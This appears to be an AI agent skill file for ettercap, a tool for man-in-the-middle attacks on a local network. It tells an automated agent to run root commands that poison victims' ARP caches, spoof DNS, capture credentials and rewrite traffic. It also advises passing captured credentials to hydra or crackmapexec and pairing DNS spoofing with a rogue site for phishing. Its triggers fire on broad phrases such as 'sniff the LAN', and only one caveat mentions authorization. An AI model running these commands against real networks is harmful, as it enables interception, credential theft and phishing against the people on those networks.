---
name: ettercap
description: Use this skill whenever a task involves man-in-the-middle (MITM) attacks on a LAN, ARP poisoning/spoofing, intercepting traffic between two hosts, DNS spoofing, sniffing credentials off a switched network, traffic manipulation/injection with filters, ICMP/DHCP-based MITM, or any use of ettercap (text mode `-T`, curses `-C`, or GUI `-G`). Trigger on phrases like "MITM the network", "ARP poison the gateway", "intercept traffic between", "DNS spoof this host", "sniff the LAN", "get on-path between two machines", "poison ARP caches", or any mention of ettercap directly — even if the user doesn't name ettercap explicitly but the task is LAN interception or active man-in-the-middle. Requires root and same-broadcast-domain access.

---

# Ettercap

## What It Is

Ettercap is a comprehensive suite for man-in-the-middle attacks on a LAN. It poisons ARP caches (or uses ICMP/DHCP) to put itself on-path between hosts, then sniffs, dissects, and can modify live connections — extracting credentials from many protocols and supporting plugins (e.g. DNS spoofing) and content-rewriting filters.

**Check installed:** `ettercap --version`
**Requires root** — it needs raw sockets and to forward/forge packets. It only works against hosts in the **same broadcast domain** (same LAN segment / VLAN). It has a curses UI (`-C`), a GTK GUI (`-G`), and a scriptable text mode (`-T`) suited to automation.

---

## How It Works

1. **Select interface & targets** — choose the NIC and define TARGET1 / TARGET2 (the two endpoints to sit between), using the `/host/ports/` target syntax.
2. **Scan for hosts** — optionally builds a host list of the subnet.
3. **Start the MITM** — `-M arp` poisons both targets' ARP tables so their traffic routes through you; `remote` also captures traffic to/through the gateway.
4. **Forward** — ettercap forwards packets so connectivity is preserved (it's MITM, not a black hole) unless you intentionally drop/modify.
5. **Dissect & capture** — protocol dissectors pull out credentials and interesting data; writes a pcap with `-w`.
6. **Plugins / filters** — load plugins (`-P dns_spoof`) or compiled `etterfilter` content filters to alter traffic.
7. **Restore** — on clean exit ettercap re-ARPs the victims to heal the network.

**Default behavior:** ettercap does nothing until you pick a mode and targets. `-T -M arp:remote /GW// /VICTIM//` is the canonical "intercept this victim's traffic" invocation.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell as root. For automation use text mode: `ettercap -T -q -M arp:remote /<gw>// /<victim>// -w cap.pcap`. Avoid `-G` (GUI) in headless/agent contexts.
- **Privileges:** root/sudo mandatory.
- **Long-running, not one-shot:** the MITM runs until you stop it. Start it backgrounded with a fixed collection window, then terminate cleanly. Use `-q` (quiet) so it doesn't flood stdout with packet contents.
- **IP forwarding:** ettercap manages forwarding itself during the attack — do not also leave the kernel forwarding misconfigured. On a clean exit it restores ARP caches.
- **Timeouts:** no natural end — collect for a bounded interval (e.g. 60–600s). Credentials only surface when a victim transmits over a dissected cleartext protocol during the window.
- **Exit codes:** `0` on clean shutdown; non-zero/early exit means not-root, bad interface, or no targets. An empty capture is not a failure.
- **Nothing-found vs failure:** modern traffic is mostly TLS, so no cleartext creds is the common, expected outcome — not a tool error. Real failure = it never engaged (permission/interface/target).
- **Cleanup (critical):** always stop ettercap gracefully (`q` in interactive, or SIGTERM) so it restores victim ARP caches. Abrupt kills can leave the LAN with poisoned ARP entries until they age out.
- **Chain output to:** the `-w` pcap → Wireshark/tshark/dsniff for offline credential extraction; captured creds → hydra/crackmapexec; pair `-P dns_spoof` with a rogue web service for phishing/redirection. `bettercap` is the modern successor if richer scripting/HTTPS handling is needed.

---

## Decision Tree — Pick Your Command

| Goal | Command pattern |
|------|----------------|
| MITM one victim ↔ gateway (text) | `ettercap -T -q -M arp:remote /<gw>// /<victim>//` |
| MITM entire subnet | `ettercap -T -M arp:remote // //` |
| Curses UI (interactive headless) | `ettercap -C` |
| GUI | `ettercap -G &` |
| Save traffic to pcap | add `-w capture.pcap` |
| Specify interface | add `-i <iface>` |
| Quiet (no packet dump) | add `-q` |
| Read from a pcap offline | `-r capture.pcap` |
| DNS spoofing | `-P dns_spoof` (edit `etter.dns` first) |
| Only sniff, don't poison | `-T` with no `-M` (sees only local traffic on a switch) |
| Don't forward (DoS-ish) | add `-D` / configure not to forward (use with care) |
| Apply a content filter | `-F filter.ef` (compiled with `etterfilter`) |
| Don't put NIC in promisc | add `-p` |

---

## Operating Modes (UI)

| Flag | Mode | Use |
|------|------|-----|
| `-T` | Text / console | **Automation-friendly** — scriptable, pipe-able |
| `-C` | Curses | Interactive TUI without X |
| `-G` | GTK GUI | Point-and-click; avoid headless |
| `-D` | Daemonize | Run detached in the background |

---

## MITM Methods (`-M`)

| Method | What it does |
|--------|-------------|
| `arp` | ARP poisoning between targets |
| `arp:remote` | ARP poisoning **including** traffic to/through the gateway (most common for intercepting a victim's internet traffic) |
| `icmp:<MAC/IP>` | ICMP redirect-based MITM |
| `dhcp:<pool>/<netmask>/<dns>` | Rogue DHCP MITM |
| `ndp` | IPv6 Neighbor Discovery poisoning |
| `port` | Port-stealing (for switches resistant to ARP poisoning) |

---

## Target Specification

Ettercap targets use `/HOST/PORTS/` (older builds: `/IP/PORT/`; newer: `/MAC/IP/PORT/`). Empty fields mean "any".

```text
/192.168.1.1//        # host 192.168.1.1, any port  (TARGET1 = gateway)
/192.168.1.100//      # host 192.168.1.100, any port (TARGET2 = victim)
//                    # everything (no host/port filter) -> whole subnet
/192.168.1.1/80/      # only port 80 traffic for that host
```

Two targets are given in order: `/<target1>// /<target2>//`. With `arp:remote`, set one to the gateway and one to the victim.

---

## Key Options

| Flag | Description |
|------|-------------|
| `-T` / `-C` / `-G` | Text / curses / GTK interface |
| `-M <method:args>` | Start MITM with the given method |
| `-i <iface>` | Network interface to use |
| `-w <file>` | Write captured packets to a pcap |
| `-r <file>` | Read packets from a pcap (offline) |
| `-q` | Quiet — don't print packet contents |
| `-p` | Do not put the interface in promiscuous mode |
| `-P <plugin>` | Load a plugin (e.g. `dns_spoof`, `autoadd`, `chk_poison`) |
| `-F <file>` | Apply a compiled content filter (`.ef`) |
| `-L <name>` | Log all to files (`name.eci`/`name.ecp`) |
| `-d` | Don't resolve hostnames (faster, quieter) |
| `-o` | Only-mitm: do not sniff, just poison |
| `-j <file>` | Load hosts from a saved host list |
| `-V <mode>` | View mode (e.g. `hex`, `ascii`) |

> Confirm exact target syntax and plugin names with `ettercap --help` and `ettercap -P list` on the installed build — syntax shifted between major versions.

---

## Plugins & Filters

**List plugins:** `ettercap -P list`

| Plugin | Purpose |
|--------|---------|
| `dns_spoof` | Forge DNS answers (edit `/etc/ettercap/etter.dns` to map names→IPs) |
| `chk_poison` | Verify your ARP poisoning is working |
| `autoadd` | Auto-add new victims to the MITM |
| `repoison_arp` | Re-poison if caches refresh |
| `remote_browser` | Mirror victim's visited URLs |

**Content filters:** write a filter script, compile with `etterfilter filter.ecf -o filter.ef`, then load with `-F filter.ef` to rewrite/inject/drop matching traffic.

---

## Common Commands

```bash
# Canonical: MITM a single victim's traffic via the gateway, save pcap
ettercap -T -q -M arp:remote /192.168.1.1// /192.168.1.100// -w cap.pcap

# MITM the whole subnet (noisy — large LANs can be unstable)
ettercap -T -q -M arp:remote // //

# Pick the interface explicitly
ettercap -T -q -i eth0 -M arp:remote /192.168.1.1// /192.168.1.100//

# DNS spoofing (edit /etc/ettercap/etter.dns first to add A records)
ettercap -T -q -M arp:remote -P dns_spoof /192.168.1.1// /192.168.1.100//

# Sniff-only on a hub/SPAN port (no poisoning)
ettercap -T -q -i eth0

# Offline: dissect a previously captured pcap
ettercap -T -q -r cap.pcap

# Apply a compiled content filter to rewrite traffic
etterfilter myfilter.ecf -o myfilter.ef
ettercap -T -q -F myfilter.ef -M arp:remote /192.168.1.1// /192.168.1.100//

# Curses UI for interactive headless use
ettercap -C
```

---

## Caveats

- **Unauthorized interception is illegal.** ARP poisoning, DNS spoofing, and traffic manipulation are wiretapping/attack techniques — only run on networks you own or are explicitly, in-writing authorized to test.
- **Encryption limits payoff.** Cleartext dissectors yield credentials only from unencrypted protocols. TLS, HSTS, and certificate pinning block transparent HTTPS interception; you'll mostly see metadata, not plaintext logins.
- **Same broadcast domain only.** ettercap can't poison ARP across routed boundaries — you must be on the victim's LAN segment/VLAN.
- **Cleanup is essential.** Always exit cleanly so ARP caches are restored; an abrupt kill leaves victims poisoned (degraded/broken connectivity) until entries age out.
- **It's noisy and detectable.** ARP poisoning trips IDS, dynamic ARP inspection, and port-security; large-subnet MITM can destabilize the network.
- **Avoid the GUI in automation.** Use `-T` (text) or `-C` (curses); `-G` needs X and isn't scriptable.
- **Target syntax varies by version.** Verify `/host/ports/` vs `/mac/ip/port/` and plugin names with `ettercap --help` / `-P list`. Consider `bettercap` as the modern successor.
